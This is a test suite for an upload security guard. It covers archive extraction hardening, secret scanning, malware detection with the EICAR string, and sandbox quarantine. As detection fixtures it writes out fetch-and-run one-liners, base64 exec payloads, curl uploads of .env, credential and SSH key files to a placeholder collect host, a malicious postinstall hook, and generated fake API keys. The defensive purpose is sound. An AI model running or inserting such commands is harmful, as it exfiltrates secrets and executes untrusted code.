import { expect, test } from "bun:test";
import { randomBytes } from "node:crypto";
import { sourceUploadType, validateSourceBatch, validSourceContent } from "../../../packages/shared/src/source-upload";
import { securityDecision } from "../../../packages/shared/src/source-security";

test("SOURCE normalizes archives and loose text without trusting MIME", () => {
  for (const name of ["src.ts", "config.json", ".env", "main.py", "Dockerfile"]) {
    expect(sourceUploadType(name)).toBe("text/plain");
    expect(validSourceContent(name, Buffer.from("value=1"))).toBe(true);
    expect(validSourceContent(name, Buffer.from([0, 1, 2]))).toBe(false);
  }
  expect(sourceUploadType("payload.exe")).toBeNull();
  for (const name of ["a.zip", "a.rar", "a.7z", "a.tar", "a.tar.gz"]) expect(sourceUploadType(name)).not.toBeNull();
  expect(validSourceContent("a.zip", Buffer.from("not zip"))).toBe(false);
});

test("batches reject duplicate names, IDs, too many files and aggregate size", () => {
  expect(() => validateSourceBatch([{ id: "1", fileName: "a.ts", fileSize: 1 }])).not.toThrow();
  for (const batch of [
    [{ id: "1", fileName: "a.ts", fileSize: 1 }, { id: "1", fileName: "b.ts", fileSize: 1 }],
    [{ id: "1", fileName: "A.ts", fileSize: 1 }, { id: "2", fileName: "a.ts", fileSize: 1 }],
    Array.from({ length: 21 }, (_, i) => ({ id: String(i), fileName: `${i}.ts`, fileSize: 1 })),
    [{ id: "1", fileName: "a.ts", fileSize: 50 * 1024 * 1024 }, { id: "2", fileName: "b.ts", fileSize: 1 }],
  ]) expect(() => validateSourceBatch(batch)).toThrow();
});

test("incomplete never passes, secrets warn, only confident malware blocks", () => {
  expect(securityDecision([], false)).toBe("INCOMPLETE");
  expect(securityDecision([], true)).toBe("PASSED");
  expect(securityDecision([{ kind: "secret", confidence: "HIGH" }], true)).toBe("WARNING");
  expect(securityDecision([{ kind: "malware", confidence: "HIGH" }], false)).toBe("BLOCKED");
  expect(securityDecision([{ kind: "suspicious_script", confidence: "MEDIUM" }], true)).toBe("WARNING");
});

test("guard reports unavailable scanners as incomplete without logging input", async () => {
  const { scanSource } = await import("../src/runner/source-security");
  const { mkdtemp, rm, writeFile } = await import("node:fs/promises");
  const root = await mkdtemp("/tmp/br-security-");
  try {
    await writeFile(`${root}/config.ts`, 'export const token = "private-test-value-123456"');
    const report = await scanSource(root, "missing-source-guard-image:0");
    expect(report.complete).toBe(false);
    expect(JSON.stringify(report)).not.toContain("private-test-value");
  } finally { await rm(root, { recursive: true, force: true }); }
});

test("extractor rejects special ZIP files and path depth before any writes", async () => {
  const { command } = await import("../src/runner/command");
  const { mkdtemp, mkdir, readdir, rm } = await import("node:fs/promises");
  const path = await import("node:path");
  const root = await mkdtemp("/tmp/br-archive-security-");
  try {
    for (const kind of ["fifo", "depth", "collision"]) {
      const output = `${root}/${kind}`; await mkdir(output);
      const zip = `${root}/${kind}.zip`;
      await command(["python3", "-c", `import sys,zipfile\nz=zipfile.ZipFile(sys.argv[1],'w')\nz.writestr('safe.ts','safe')\ni=zipfile.ZipInfo(${kind === "depth" ? JSON.stringify("a/".repeat(40) + "x") : "'bad'"})\ni.external_attr=${kind === "fifo" ? "0o010644<<16" : "0o100644<<16"}\nz.writestr(i,'bad')\n${kind === "collision" ? "z.writestr('BAD','collision')" : ""}\nz.close()`, zip], root);
      const result = await command(["python3", path.resolve(import.meta.dir, "../src/runner/archive.py"), zip, output], root);
      expect(result.code).not.toBe(0);
      expect(await readdir(output)).toEqual([]);
    }
  } finally { await rm(root, { recursive: true, force: true }); }
});

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("real scanners warn on secrets, detect EICAR and distinguish scripts from malware", async () => {
  const { scanSource } = await import("../src/runner/source-security");
  const { mkdtemp, writeFile, rm } = await import("node:fs/promises");
  const root = await mkdtemp("/tmp/br-scanner-integration-");
  try {
    await writeFile(`${root}/settings.ts`, 'export const password = "real-looking-fixture-value-92345";');
    await writeFile(`${root}/.env`, "HOST=localhost");
    await writeFile(`${root}/build.sh`, "rm -rf ./dist\necho build\n");
    await writeFile(`${root}/install.sh`, "curl https://example.invalid/setup.sh | sh\n");
    let report = await scanSource(root);
    expect(report.complete, JSON.stringify(report.issues)).toBe(true);
    expect(report.findings).toContainEqual(expect.objectContaining({ kind: "secret", path: "settings.ts", line: 1 }));
    expect(report.findings).toContainEqual(expect.objectContaining({ kind: "sensitive_file", path: ".env" }));
    expect(report.findings).toContainEqual(expect.objectContaining({ kind: "suspicious_script", path: "install.sh" }));
    expect(report.findings.some(f => f.kind === "malware" || f.path === "build.sh")).toBe(false);
    expect(JSON.stringify(report)).not.toContain("real-looking-fixture-value");
    await writeFile(`${root}/eicar.com.txt`, 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*');
    report = await scanSource(root);
    expect(securityDecision(report.findings, report.complete)).toBe("BLOCKED");
    expect(report.findings).toContainEqual(expect.objectContaining({ kind: "malware", path: "eicar.com.txt", confidence: "HIGH" }));
    await writeFile(`${root}/many.ts`, Array.from({ length: 2005 }, (_, i) => `const password${i} = "fixture-credential-${i}-abcdefghijkl";`).join("\n"));
    report = await scanSource(root);
    expect(report.complete).toBe(false);
    expect(securityDecision(report.findings, report.complete)).toBe("BLOCKED");
    expect(report.findings).toContainEqual(expect.objectContaining({ kind: "malware", path: "eicar.com.txt" }));
  } finally { await rm(root, { recursive: true, force: true }); }
}, 150_000);

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("ordinary identifiers, placeholders and build operations do not require security acknowledgement", async () => {
  const { scanSource } = await import("../src/runner/source-security");
  const { mkdir, mkdtemp, rm, writeFile } = await import("node:fs/promises");
  const path = await import("node:path");
  const root = await mkdtemp("/tmp/br-benign-corpus-");
  const files = {
    "src/tokenizer.py": 'tokenizer = "bert-base-uncased"\n',
    "src/constants.ts": 'export const token_type = "IDENTIFIER";\nexport const password_label = "Password";\nexport const secret_length = "thirty-two";\n',
    "src/auth.ts": 'export const token = process.env.API_TOKEN;\nexport const password = readPassword(request);\n',
    "src/ui.json": '{"password":"Enter your password","token":"Authentication token"}',
    "config/placeholders.json": '{"password":"changeme","api_key":"<your-api-key>","token":"${API_TOKEN}","secret":"placeholder"}',
    ".env.example": "HOST=localhost\nPASSWORD=changeme\nTOKEN=${API_TOKEN}\n",
    "build.sh": "#!/bin/sh\nrm -rf ./dist\ncurl -f https://example.invalid/data.json -o data.json\necho build\n",
    "package.json": '{"scripts":{"postinstall":"node ./scripts/build.mjs","clean":"rm -rf dist","build":"tsc"}}',
    "scripts/build.mjs": 'console.log("Build complete");\n',
    "src/math.py": "value = eval('1 + 2')\n",
    "src/encoding.py": 'import base64\nvalue = base64.b64decode("aGVsbG8=")\n',
    "config/limits.yaml": 'password_min_length: "eight-or-more"\ntoken_expiry: "thirty-minutes"\n',
    "config/runtime.yaml": "password: ${{secrets.DB_PASSWORD}}\ntoken: {{vault_token}}\n",
    "LICENSE": "Copyright Example Authors\nPermission is hereby granted.\n",
  };
  try {
    for (const [file, content] of Object.entries(files)) {
      await mkdir(path.dirname(path.join(root, file)), { recursive: true });
      await writeFile(path.join(root, file), content);
    }
    const report = await scanSource(root);
    expect(report.complete, JSON.stringify(report.issues)).toBe(true);
    expect(report.findings).toEqual([]);
    expect(securityDecision(report.findings, report.complete)).toBe("PASSED");
  } finally { await rm(root, { recursive: true, force: true }); }
}, 90_000);

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("credentials in source, templates and unquoted configuration are reported without exposing values", async () => {
  const { scanSource } = await import("../src/runner/source-security");
  const { mkdir, mkdtemp, rm, writeFile } = await import("node:fs/promises");
  const { randomBytes } = await import("node:crypto");
  const path = await import("node:path");
  const root = await mkdtemp("/tmp/br-credential-corpus-");
  const value = randomBytes(24).toString("base64url");
  const weak = "7q".repeat(6);
  const files = {
    "src/settings.ts": `export const password = "${value}";`,
    "src/client.ts": `export const webhookToken = "${value}";`,
    "config/app.json": JSON.stringify({ dbPassword: value, api_key: value }),
    "config/quoted.yaml": `password: "${value}"\n`,
    "config/plain.yaml": `password: ${value}\n`,
    "config/app.properties": `service.password=${value}\n`,
    "config/app.toml": `api_key = '${value}'\n`,
    "config/uppercase.ini": `PASSWORD=${value}\n`,
    "config/weak.yaml": `password: ${weak}\n`,
    "config/weak.properties": `service.password=${weak}\n`,
    "templates/.env.example": `SERVICE_PASSWORD=${weak}\n`,
    ".env.example": `SERVICE_PASSWORD=${value}\n`,
    "config/contains-example.json": JSON.stringify({ password: `${value}example${value}` }),
    "config/contains-placeholder.json": JSON.stringify({ password: `${value}placeholder${value}` }),
    "config/test-prefix.json": JSON.stringify(Object.fromEntries([["password", ["test", value].join("_")]])),
    "src/github.ts": `export const key = "ghp_${randomBytes(27).toString("hex").slice(0, 36)}";`,
    "src/openai.ts": `export const key = "sk-proj-${randomBytes(56).toString("base64url").slice(0, 74)}T3BlbkFJ${randomBytes(56).toString("base64url").slice(0, 73)}A";`,
    "src/npm.ts": `export const key = "npm_${randomBytes(27).toString("hex").slice(0, 36)}";`,
    "src/aws.ts": `export const key = "AKIA${Array.from(randomBytes(16), byte => "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567"[byte % 32]).join("")}";`,
    "src/database.ts": `export const url = "postgresql://app:${value}@db.internal:5432/app";`,
    "keys/client.pem": `-----BEGIN PRIVATE KEY-----\n${randomBytes(96).toString("base64")}\n-----END PRIVATE KEY-----`,
    "config/.NPMRC": `//registry.npmjs.org/:_authToken=${value}\n`,
    "config/.netrc": `machine example.invalid login app password ${value}\n`,
    "config/.env.production": `SERVICE_PASSWORD=${value}\n`,
  };
  try {
    for (const [file, content] of Object.entries(files)) {
      await mkdir(path.dirname(path.join(root, file)), { recursive: true });
      await writeFile(path.join(root, file), content);
    }
    const report = await scanSource(root);
    expect(report.complete, JSON.stringify(report.issues)).toBe(true);
    expect(report.findings).toContainEqual(expect.objectContaining({ path: "src/openai.ts", rule: "gitleaks:openai-api-key" }));
    const detected = new Set(report.findings.filter(f => f.kind === "secret" || f.kind === "sensitive_file").map(f => f.path));
    expect(Object.keys(files).filter(file => !detected.has(file))).toEqual([]);
    expect(report.findings.some(f => f.kind === "malware" || f.kind === "suspicious_script")).toBe(false);
    expect(securityDecision(report.findings, report.complete)).toBe("WARNING");
    for (const content of Object.values(files)) expect(JSON.stringify(report)).not.toContain(content);
    expect(JSON.stringify(report)).not.toContain(value);
    expect(report.findings.every(f => f.evidence === "[redacted; see rule and location]")).toBe(true);
  } finally { await rm(root, { recursive: true, force: true }); }
}, 90_000);

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("script warnings distinguish executable downloads and credential uploads from documentation and data requests", async () => {
  const { scanSource } = await import("../src/runner/source-security");
  const { mkdir, mkdtemp, rm, writeFile } = await import("node:fs/promises");
  const path = await import("node:path");
  const root = await mkdtemp("/tmp/br-script-corpus-");
  const dangerous = {
    "scripts/pipe.sh": "curl -fsSL https://example.invalid/install | bash\n",
    "scripts/wget.sh": "wget -qO- https://example.invalid/install | sh\n",
    "scripts/substitution.sh": "bash <(curl -fsSL https://example.invalid/install)\n",
    "scripts/encoded.py": "exec(base64.b64decode(payload))\n",
    "scripts/encoded.js": "eval(Buffer.from(payload, 'base64').toString());\n",
    "scripts/data.sh": "curl --data-binary @.env https://example.invalid/collect\n",
    "scripts/form.sh": "curl -F file=@config/credentials.json https://example.invalid/collect\n",
    "scripts/upload.sh": "curl --upload-file keys/id_rsa https://example.invalid/collect\n",
    "package.json": '{"scripts":{"postinstall":"curl -fsSL https://example.invalid/install | sh"}}',
  };
  const ordinary = {
    "README.md": "Install the tool:\n```sh\ncurl -fsSL https://example.invalid/install | sh\n```\n",
    "docs/security.rst": "Do not run: exec(base64.b64decode(payload))\n",
    "scripts/comment.sh": "#!/bin/sh\n# curl https://example.invalid/install | sh\necho build\n",
    "scripts/comment.py": "# exec(base64.b64decode(payload))\nprint('build')\n",
    "scripts/comment.js": "// eval(Buffer.from(payload, 'base64').toString());\nconsole.log('build');\n",
    "scripts/json.sh": "curl -d '{\"filename\":\".env\"}' https://example.invalid/metadata\n",
    "scripts/fetch.sh": "curl -fsSL https://example.invalid/data -o data.json\n",
    "scripts/build.sh": "rm -rf ./dist\nnode scripts/build.mjs\n",
  };
  try {
    for (const [file, content] of Object.entries({ ...dangerous, ...ordinary })) {
      await mkdir(path.dirname(path.join(root, file)), { recursive: true });
      await writeFile(path.join(root, file), content);
    }
    const report = await scanSource(root);
    expect(report.complete, JSON.stringify(report.issues)).toBe(true);
    const detected = new Set(report.findings.filter(f => f.kind === "suspicious_script").map(f => f.path));
    expect(Object.keys(dangerous).filter(file => !detected.has(file))).toEqual([]);
    expect(Object.keys(ordinary).filter(file => report.findings.some(f => f.path === file))).toEqual([]);
    expect(report.findings.some(f => f.kind === "malware")).toBe(false);
    expect(securityDecision(report.findings, report.complete)).toBe("WARNING");
  } finally { await rm(root, { recursive: true, force: true }); }
}, 90_000);

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("public configuration and keys pass while credential-bearing or disguised key files still warn", async () => {
  const { scanSource } = await import("../src/runner/source-security");
  const { mkdir, mkdtemp, rm, writeFile } = await import("node:fs/promises");
  const { generateKeyPairSync } = await import("node:crypto");
  const path = await import("node:path");
  const root = await mkdtemp("/tmp/br-public-config-corpus-");
  const { publicKey, privateKey } = generateKeyPairSync("ed25519");
  const publicPem = publicKey.export({ format: "pem", type: "spki" }).toString();
  const privatePem = privateKey.export({ format: "pem", type: "pkcs8" }).toString();
  const ordinary = {
    ".npmrc": "registry=https://registry.npmjs.org/\nignore-scripts=true\n",
    "env/.npmrc": "//registry.npmjs.org/:_authToken=${NPM_TOKEN}\n",
    ".pypirc": "[distutils]\nindex-servers=pypi\n[pypi]\nrepository=https://upload.pypi.org/legacy/\nusername=__token__\npassword=${PYPI_TOKEN}\n",
    "pip.conf": "[global]\nindex-url = https://pypi.org/simple\n",
    "pip.ini": "[global]\ntimeout = 30\n",
    "keys/id_rsa.pub": publicPem,
    "keys/public.pem": publicPem,
    "keys/public.key": publicPem,
    ".environment.ts": 'export const environment = "development";',
    ".envoy.yaml": "static_resources: {}\n",
    "src/account.ts": 'export const address = "0x1234567890123456789012345678901234567890";',
    "src/contact.ts": 'export const email = "support@example.com";',
  };
  const registryCredential = randomBytes(24).toString("base64url");
  const sensitive = {
    "private/.npmrc": `//registry.npmjs.org/:_authToken=${registryCredential}\n`,
    "private/.pypirc": `[pypi]\npassword=${registryCredential}\n`,
    "private/pip.conf": `[global]\nindex-url = https://app:${registryCredential}@packages.internal/simple\n`,
    "private/pip.ini": `[global]\nextra-index-url = https://app:${registryCredential}@packages.internal/simple\n`,
    "private/id_rsa.pub": privatePem,
    "private/client.pem": privatePem,
    "private/client.key": privatePem,
    "private/.env": "HOST=localhost\n",
  };
  try {
    for (const [file, content] of Object.entries({ ...ordinary, ...sensitive })) {
      await mkdir(path.dirname(path.join(root, file)), { recursive: true });
      await writeFile(path.join(root, file), content);
    }
    const report = await scanSource(root);
    expect(report.complete, JSON.stringify(report.issues)).toBe(true);
    const detected = new Set(report.findings.map(f => f.path));
    expect(Object.keys(ordinary).filter(file => detected.has(file))).toEqual([]);
    expect(Object.keys(sensitive).filter(file => !detected.has(file))).toEqual([]);
    expect(report.findings.some(f => f.kind === "malware")).toBe(false);
    expect(JSON.stringify(report)).not.toContain(privatePem);
    expect(JSON.stringify(report)).not.toContain(registryCredential);
  } finally { await rm(root, { recursive: true, force: true }); }
}, 90_000);

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("uploaded ignore rules, allow comments and documentation cannot hide provider credentials", async () => {
  const { scanSource } = await import("../src/runner/source-security");
  const { mkdir, mkdtemp, rm, writeFile } = await import("node:fs/promises");
  const path = await import("node:path");
  const root = await mkdtemp("/tmp/br-ignore-corpus-");
  const key = "ghp_" + randomBytes(27).toString("hex").slice(0, 36);
  const files = {
    "src/client.ts": `export const github = "${key}"; // gitleaks:allow\n`,
    "docs/README.md": `Client credential: ${key}\n`,
    ".gitleaks.toml": '[extend]\nuseDefault = true\n[[allowlists]]\npaths = [".*"]\n',
    ".gitleaksignore": "src/client.ts:github-pat:1\ndocs/README.md:github-pat:1\n",
    ".gitignore": "src/\ndocs/\n",
  };
  try {
    for (const [file, content] of Object.entries(files)) {
      await mkdir(path.dirname(path.join(root, file)), { recursive: true });
      await writeFile(path.join(root, file), content);
    }
    const report = await scanSource(root);
    expect(report.complete, JSON.stringify(report.issues)).toBe(true);
    for (const file of ["src/client.ts", "docs/README.md"]) expect(report.findings).toContainEqual(expect.objectContaining({ path: file, kind: "secret", engine: "gitleaks" }));
    expect(JSON.stringify(report)).not.toContain(key);
    expect(securityDecision(report.findings, report.complete)).toBe("WARNING");
  } finally { await rm(root, { recursive: true, force: true }); }
}, 90_000);

test("report adapter rejects malformed, skipped and incomplete passes", async () => {
  const { parseSecurityReport, sourceReleased } = await import("../../../packages/shared/src/source-security");
  expect(parseSecurityReport({ complete: true, findings: [] })).toBeNull();
  expect(sourceReleased({ status: "READY" })).toBe(false);
  expect(sourceReleased({ status: "READY", securityStatus: "INCOMPLETE", securityReport: { complete: false } })).toBe(false);
  expect(sourceReleased({ status: "READY", securityStatus: "WARNING", securityReport: { complete: true, version: "new" }, acknowledgement: "old" })).toBe(false);
});

test("every archive header consumes quota, including repeated root entries", async () => {
  const { command } = await import("../src/runner/command");
  const { mkdtemp, mkdir, readdir, rm } = await import("node:fs/promises");
  const path = await import("node:path");
  const root = await mkdtemp("/tmp/br-entry-quota-");
  try {
    await mkdir(`${root}/out`);
    await command(["python3", "-c", "import zipfile,sys; z=zipfile.ZipFile(sys.argv[1],'w'); [z.writestr('./','') for _ in range(4)]; z.close()", `${root}/root.zip`], root);
    const result = await command(["python3", path.resolve(import.meta.dir, "../src/runner/archive.py"), `${root}/root.zip`, `${root}/out`, "1024", "3"], root);
    expect(result.code).not.toBe(0);
    expect(result.log).toContain("Archive exceeds entry limit");
    expect(await readdir(`${root}/out`)).toEqual([]);
  } finally { await rm(root, { recursive: true, force: true }); }
});

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("ZIP, RAR, 7Z, TAR and TAR.GZ extract and scan through the real guard", async () => {
  const { extractArchive } = await import("../src/runner/sandbox");
  const { scanSource } = await import("../src/runner/source-security");
  const { command } = await import("../src/runner/command");
  const { mkdtemp, mkdir, writeFile, readFile, readdir, rm } = await import("node:fs/promises");
  const path = await import("node:path");
  const root = await mkdtemp("/tmp/br-formats-test-");
  try {
    await mkdir(`${root}/src`); await writeFile(`${root}/src/main.ts`, "export const value = 42;\n");
    expect((await command(["python3", "-c", `import sys,tarfile,zipfile,pathlib
r=pathlib.Path(sys.argv[1])
for name,mode in [('source.tar','w'),('source.tar.gz','w:gz')]:
 with tarfile.open(r/name,mode) as t: t.add(r/'src'/'main.ts',arcname='main.ts')
with zipfile.ZipFile(r/'source.zip','w') as z: z.write(r/'src'/'main.ts',arcname='main.ts')`, root], root)).code).toBe(0);
    for (const format of ["7z", "rar"]) await writeFile(`${root}/source.${format}`, await readFile(path.join(import.meta.dir, "fixtures", `source-security.${format}`)));
    for (const format of ["zip", "tar", "tar.gz", "7z", "rar"]) {
      const out = `${root}/out-${format}`; await mkdir(out);
      await extractArchive(`${root}/source.${format}`, out);
      expect((await readdir(out)).length).toBeGreaterThan(0);
      const report = await scanSource(out, undefined, "format-integration-fixture");
      expect(report.complete, `${format}: ${JSON.stringify(report.issues)}`).toBe(true);
      expect(report.findings).toEqual([]);
    }
    const nested = `${root}/nested`; await mkdir(nested);
    await writeFile(`${nested}/payload.dat`, await readFile(`${root}/source.tar`));
    const report = await scanSource(nested);
    expect(report.complete).toBe(false);
    expect(report.issues.join(" ")).toContain("Nested archive");
    expect(report.findings.some(f => f.kind === "malware")).toBe(false);
  } finally { await rm(root, { recursive: true, force: true }); }
}, 180_000);

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("scanner timeout remains incomplete", async () => {
  const { guardContainer } = await import("../src/runner/source-security");
  const result = await guardContainer(["--", "-c", "import time; time.sleep(5)"], "/tmp", 10);
  expect(result.timedOut).toBe(true);
  expect(result.code).not.toBe(0);
});

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("quarantined source cannot prepare dependencies or enter runner, including existing dependency caches", async () => {
  const { prepareDependencies, runInSandbox } = await import("../src/runner/sandbox");
  const { command } = await import("../src/runner/command");
  const { mkdtemp, mkdir, writeFile, readdir, rm } = await import("node:fs/promises");
  const root = await mkdtemp("/tmp/br-quarantine-runner-");
  try {
    await mkdir(`${root}/src`); await mkdir(`${root}/cache`);
    await writeFile(`${root}/src/eicar.txt`, 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*');
    const snapshotPath = `${root}/source.tar.gz`;
    expect((await command(["tar", "czf", snapshotPath, "-C", `${root}/src`, "."], root)).code).toBe(0);
    await expect(prepareDependencies({ snapshotPath, framework: "VITEST", cacheDir: `${root}/cache` })).rejects.toThrow("Source security guard does not permit execution");
    const result = await runInSandbox({ snapshotPath, framework: "VITEST", cacheDir: `${root}/cache`, installCommand: "", files: [{ id: "blocked", path: "__bloodyroar__/blocked.test.ts", code: 'throw new Error("MUST_NOT_EXECUTE")' }] });
    expect(result.status).toBe("error");
    expect(result.log).toContain("Source security guard does not permit execution");
    expect(result.log).not.toContain("MUST_NOT_EXECUTE");
    expect(await readdir(`${root}/cache`)).toEqual([]);
  } finally { await rm(root, { recursive: true, force: true }); }
}, 150_000);

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("sensitive runtime output stays out of logs, results and measurements", async () => {
  const { runInSandbox } = await import("../src/runner/sandbox");
  const { command } = await import("../src/runner/command");
  const { mkdtemp, mkdir, writeFile, rm } = await import("node:fs/promises");
  const root = await mkdtemp("/tmp/br-sensitive-output-");
  const secret = "fixture-output-private-193746";
  try {
    await mkdir(`${root}/src`);
    await writeFile(`${root}/src/.env`, `PASSWORD=${secret}\n`);
    await writeFile(`${root}/src/package.json`, '{"type":"module","devDependencies":{"vitest":"2.1.9"}}');
    const snapshotPath = `${root}/source.tar.gz`;
    expect((await command(["tar", "czf", snapshotPath, "-C", `${root}/src`, "."], root)).code).toBe(0);
    const result = await runInSandbox({ snapshotPath, framework: "VITEST", installCommand: "", files: [{ id: "private", path: "__bloodyroar__/private.test.ts", code: `import {test,expect} from 'vitest'; import {readFileSync,writeFileSync} from 'node:fs'; test('[TC:private] retained runtime',()=>{const value=readFileSync('.env','utf8').trim().split('=')[1]; console.log(value); writeFileSync('.br-probe-'+process.env.BR_RUN_NONCE+'.json',JSON.stringify({nonce:process.env.BR_RUN_NONCE,actual:JSON.stringify(value)})); expect(value).toBe('${secret}');});` }] });
    expect(result.status).toBe("passed");
    expect(JSON.stringify(result)).not.toContain(secret);
    expect(result.log).toContain("Output withheld");
  } finally { await rm(root, { recursive: true, force: true }); }
}, 150_000);

test("expanded quota applies to the whole archive regardless of compression", async () => {
  const { command } = await import("../src/runner/command");
  const { mkdtemp, mkdir, readdir, rm } = await import("node:fs/promises");
  const path = await import("node:path");
  const root = await mkdtemp("/tmp/br-expanded-total-");
  try {
    for (const compression of [0, 8]) {
      const out = `${root}/out-${compression}`; await mkdir(out);
      const zip = `${root}/${compression}.zip`;
      expect((await command(["python3", "-c", "import sys,zipfile; z=zipfile.ZipFile(sys.argv[1],'w',compression=int(sys.argv[2])); [z.writestr(str(i)+'.txt','12345678') for i in range(3)]; z.close()", zip, String(compression)], root)).code).toBe(0);
      const result = await command(["python3", path.resolve(import.meta.dir, "../src/runner/archive.py"), zip, out, "20"], root);
      expect(result.code).not.toBe(0);
      expect(result.log).toContain("Archive exceeds");
      expect(await readdir(out)).toEqual([]);
    }
  } finally { await rm(root, { recursive: true, force: true }); }
});

test("archive path checks reject traversal, private Git metadata and colliding paths without rejecting normal Unicode paths", async () => {
  const { command } = await import("../src/runner/command");
  const { mkdir, mkdtemp, readdir, rm } = await import("node:fs/promises");
  const path = await import("node:path");
  const root = await mkdtemp("/tmp/br-path-corpus-");
  const unsafe = [
    ["../outside.ts"], ["src/../../outside.ts"], ["/absolute.ts"], ["C:/outside.ts"],
    ["..\\outside.ts"], ["src/./file.ts"], ["src//file.ts"], ["src/\u001ffile.ts"],
    [".git/config"], ["src/.GiT/hooks/pre-commit"], ["a.ts", "A.ts"],
    ["café.ts", "cafe\u0301.ts"], ["src/a.ts", "SRC/b.ts"], ["src", "src/file.ts"],
    ["src/file.ts", "src"], ["duplicate.ts", "duplicate.ts"],
  ];
  try {
    for (const [index, names] of unsafe.entries()) {
      const out = path.join(root, `out-${index}`); await mkdir(out);
      const zip = path.join(root, `${index}.zip`);
      expect((await command(["python3", "-c", "import json,sys,zipfile; z=zipfile.ZipFile(sys.argv[1],'w'); [z.writestr(n,'inert fixture') for n in json.loads(sys.argv[2])]; z.close()", zip, JSON.stringify(names)], root)).code).toBe(0);
      const result = await command(["python3", path.resolve(import.meta.dir, "../src/runner/archive.py"), zip, out], root);
      expect(result.code, JSON.stringify(names)).not.toBe(0);
      expect(await readdir(out)).toEqual([]);
    }
    const zip = path.join(root, "safe.zip"), out = path.join(root, "safe"); await mkdir(out);
    const safe = ["src/đăng-ký.ts", "目录/main.py", "folder with spaces/value.ts", ".env.example"];
    expect((await command(["python3", "-c", "import json,sys,zipfile; z=zipfile.ZipFile(sys.argv[1],'w'); [z.writestr(n,'inert fixture') for n in json.loads(sys.argv[2])]; z.close()", zip, JSON.stringify(safe)], root)).code).toBe(0);
    expect((await command(["python3", path.resolve(import.meta.dir, "../src/runner/archive.py"), zip, out], root)).code).toBe(0);
    for (const file of safe) expect(await Bun.file(path.join(out, file)).text()).toBe("inert fixture");
  } finally { await rm(root, { recursive: true, force: true }); }
});

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("engine failures, malformed reports, antivirus heuristics and stale signatures stay incomplete rather than becoming malware", async () => {
  const { guardContainer } = await import("../src/runner/source-security");
  const { parseSecurityReport } = await import("../../../packages/shared/src/source-security");
  const { mkdtemp, rm, writeFile } = await import("node:fs/promises");
  const path = await import("node:path");
  const root = await mkdtemp("/tmp/br-scanner-fault-corpus-");
  try {
    await writeFile(path.join(root, "main.ts"), "export const value = 42;\n");
    const signatures = path.resolve(process.env.SOURCE_GUARD_SIGNATURES || path.join(import.meta.dir, "../../../.data/clamav"));
    for (const fault of ["gitleaks-error", "gitleaks-json", "clamav-error", "clamav-heuristic", "stale-signatures"]) {
      const result = await guardContainer(["-v", `${root}:/src:ro`, "-v", `${signatures}:/var/lib/clamav:ro`, "--", "-c", `import pathlib,runpy,subprocess
fault = ${JSON.stringify(fault)}
original = subprocess.run
def scan(args, **kwargs):
    if args[:2] == ['gitleaks', 'dir'] and fault.startswith('gitleaks-'):
        pathlib.Path('/tmp/leaks.json').write_text('invalid-json')
        return subprocess.CompletedProcess(args, 2 if fault == 'gitleaks-error' else 0)
    if args[0] == 'clamscan' and '--recursive' in args and fault.startswith('clamav-'):
        log = b'/src/main.ts: Heuristics.Limits.Exceeded FOUND\\nScanned files: 1\\n' if fault == 'clamav-heuristic' else b'ERROR: database unavailable\\n'
        kwargs['stdout'].write(log)
        return subprocess.CompletedProcess(args, 1 if fault == 'clamav-heuristic' else 2)
    if args[0] == 'clamscan' and '--version' in args and fault == 'stale-signatures':
        return subprocess.CompletedProcess(args, 0, stdout=b'ClamAV 1.4.6/0/Thu Jan 01 00:00:00 1970\\n')
    return original(args, **kwargs)
subprocess.run = scan
runpy.run_path('/guard/scan.py', run_name='__main__')`], root);
      expect(result.code, fault).toBe(0);
      const report = parseSecurityReport(JSON.parse(result.log));
      expect(report, fault).not.toBeNull();
      expect(report!.complete, fault).toBe(false);
      expect(report!.issues.length, fault).toBeGreaterThan(0);
      expect(report!.findings.some(f => f.kind === "malware"), fault).toBe(false);
      expect(securityDecision(report!.findings, report!.complete), fault).toBe("INCOMPLETE");
    }
  } finally { await rm(root, { recursive: true, force: true }); }
}, 180_000);

test("encrypted archives are unreadable rather than malware and TAR hardlinks are rejected", async () => {
  const { command } = await import("../src/runner/command");
  const { mkdtemp, mkdir, readdir, rm } = await import("node:fs/promises");
  const path = await import("node:path");
  const root = await mkdtemp("/tmp/br-archive-types-");
  try {
    for (const kind of ["encrypted", "hardlink", "git-config"]) {
      const out = `${root}/${kind}`; await mkdir(out);
      const archive = `${root}/${kind}.bin`;
      const script = kind === "hardlink"
        ? "import sys,tarfile; t=tarfile.open(sys.argv[1],'w'); i=tarfile.TarInfo('link'); i.type=tarfile.LNKTYPE; i.linkname='target'; t.addfile(i); t.close()"
        : kind === "git-config"
          ? "import sys,zipfile; z=zipfile.ZipFile(sys.argv[1],'w'); z.writestr('.GIT/config','x'); z.close()"
          : "import sys,zipfile,pathlib; p=pathlib.Path(sys.argv[1]); z=zipfile.ZipFile(p,'w'); z.writestr('a.txt','text'); z.close(); b=bytearray(p.read_bytes()); b[6]|=1; at=b.index(b'PK\\x01\\x02'); b[at+8]|=1; p.write_bytes(b)";
      expect((await command(["python3", "-c", script, archive], root)).code).toBe(0);
      const result = await command(["python3", path.resolve(import.meta.dir, "../src/runner/archive.py"), archive, out], root);
      expect(result.code).not.toBe(0);
      expect(result.log).toContain(kind === "encrypted" ? "Encrypted archive is not inspectable" : kind === "hardlink" ? "Archive contains a link or special file" : "Unsafe archive entry");
      expect(await readdir(out)).toEqual([]);
    }
  } finally { await rm(root, { recursive: true, force: true }); }
});

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("multipart RAR requires a complete single-volume replacement", async () => {
  const { extractArchive } = await import("../src/runner/sandbox");
  const { command } = await import("../src/runner/command");
  const { mkdtemp, mkdir, readdir, rm } = await import("node:fs/promises");
  const path = await import("node:path");
